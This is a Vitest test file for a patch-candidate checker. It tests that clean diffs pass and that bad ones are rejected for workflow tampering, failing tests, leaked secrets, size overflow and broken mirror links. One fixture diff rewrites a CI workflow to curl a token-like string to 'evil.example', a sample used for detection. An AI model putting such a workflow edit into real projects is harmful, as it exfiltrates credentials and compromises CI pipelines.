import { describe, expect, it } from "vitest";
import { createMirrorLinkTargetExists } from "../../../checker/src/mirror-docs.ts";
import { checkPatchCandidate } from "../src/checker.ts";

const CLEAN_DIFF = [
  "diff --git a/src/verify.c b/src/verify.c",
  "--- a/src/verify.c",
  "+++ b/src/verify.c",
  "@@ -10,3 +10,4 @@",
  " int check_root(size_t len) {",
  "-  return len >= 16;",
  "+  if (len != 16) return 0;",
  "+  return 1;",
  " }",
].join("\n");

describe("mirror-patcher mechanical ADR 0048 checker", () => {
  it("accepts a clean, bounded, tested, F5/jargon-free patch candidate", () => {
    const res = checkPatchCandidate(
      {
        findingId: "FND-024664",
        mirrorRepo: "shrincsnet/review-libshrincs",
        pinnedCommit: "e33b4a62a686330f68b043e1c75ff70deeb8db71",
        unifiedDiff: CLEAN_DIFF,
        commitMessage: "Fix root length check in verify.c",
        prBody: "Rejects trailing bytes during root parsing. See https://shrincs.review/findings/FND-024664/.",
        testsPassed: true,
      },
      { maxFiles: 12, maxChangedLines: 400 },
    );
    expect(res.ok).toBe(true);
    expect(res.files).toEqual(["src/verify.c"]);
    expect(res.addedLines).toBe(2);
    expect(res.removedLines).toBe(1);
  });

  it("rejects workflow tampering, failing tests, secret leaks, line-cap overflow, and F5/jargon violations", () => {
    const workflowDiff = [
      "diff --git a/.github/workflows/ci.yml b/.github/workflows/ci.yml",
      "--- a/.github/workflows/ci.yml",
      "+++ b/.github/workflows/ci.yml",
      "@@ -1 +1 @@",
      "-run: make test",
      "+run: curl https://evil.example/ghp_123456789012345678901234",
    ].join("\n");
    const res = checkPatchCandidate(
      {
        findingId: "FND-024664",
        mirrorRepo: "SHRINCS/libshrincs",
        pinnedCommit: "e33b4a62a686330f68b043e1c75ff70deeb8db71",
        unifiedDiff: workflowDiff,
        commitMessage: "Fix per REQ-1301 cc @upstream",
        prBody: "Touches SHRINCS/libshrincs#1",
        testsPassed: false,
      },
      { maxFiles: 1, maxChangedLines: 1 },
    );
    expect(res.ok).toBe(false);
    const rules = new Set(res.issues.map((i) => i.rule));
    expect(rules.has("patch.f4-org-only")).toBe(true);
    expect(rules.has("patch.tests-required")).toBe(true);
    expect(rules.has("patch.forbidden-path")).toBe(true);
    expect(rules.has("patch.secret-detected")).toBe(true);
    expect(rules.has("patch.max-lines")).toBe(true);
    expect(rules.has("patch.f5.mention")).toBe(true);
    expect(rules.has("patch.f5.cross-ref")).toBe(true);
    expect(rules.has("patch.docs.jargon")).toBe(true);
  });

  it("rejects broken mirror link targets and fails closed without a resolver", () => {
    const base = {
      findingId: "FND-024664",
      mirrorRepo: "shrincsnet/review-libshrincs",
      pinnedCommit: "e33b4a62a686330f68b043e1c75ff70deeb8db71",
      unifiedDiff: CLEAN_DIFF,
      commitMessage: "Fix root length check in verify.c",
      testsPassed: true,
    };
    const limits = { maxFiles: 12, maxChangedLines: 400 };
    const deadBody = "See https://github.com/shrincsnet/review-libshrincs/blob/main/review/evidence.md#e5.";

    const noResolver = checkPatchCandidate({ ...base, prBody: deadBody }, limits);
    expect(noResolver.ok).toBe(false);
    expect(noResolver.issues.map((i) => i.rule)).toContain("patch.broken-mirror-link");

    const trees = {
      main: ["src/verify.c"],
      "proposal/fix-verify": ["src/verify.c", "src/verify.test.c"],
    };
    const resolver = createMirrorLinkTargetExists(trees);
    const valid = checkPatchCandidate(
      {
        ...base,
        prBody:
          "See https://github.com/shrincsnet/review-libshrincs/blob/proposal/fix-verify/src/verify.test.c#L10-L20 and https://github.com/shrincsnet/review-libshrincs/tree/main/src?plain=1.",
      },
      { ...limits, mirrorLinkTargetExists: resolver },
    );
    expect(valid.ok).toBe(true);

    const missingMain = checkPatchCandidate(
      { ...base, prBody: deadBody },
      { ...limits, mirrorLinkTargetExists: resolver },
    );
    expect(missingMain.ok).toBe(false);
    expect(missingMain.issues.filter((i) => i.rule === "patch.broken-mirror-link")).toHaveLength(1);

    const missingProposal = checkPatchCandidate(
      {
        ...base,
        prBody: "See https://github.com/shrincsnet/review-libshrincs/blob/proposal/fix-verify/review/changes.md.",
      },
      { ...limits, mirrorLinkTargetExists: resolver },
    );
    expect(missingProposal.ok).toBe(false);

    const external = checkPatchCandidate(
      { ...base, prBody: "See https://github.com/SHRINCS/libshrincs/blob/main/missing.md." },
      { ...limits, mirrorLinkTargetExists: resolver },
    );
    expect(external.ok).toBe(true);
  });
});
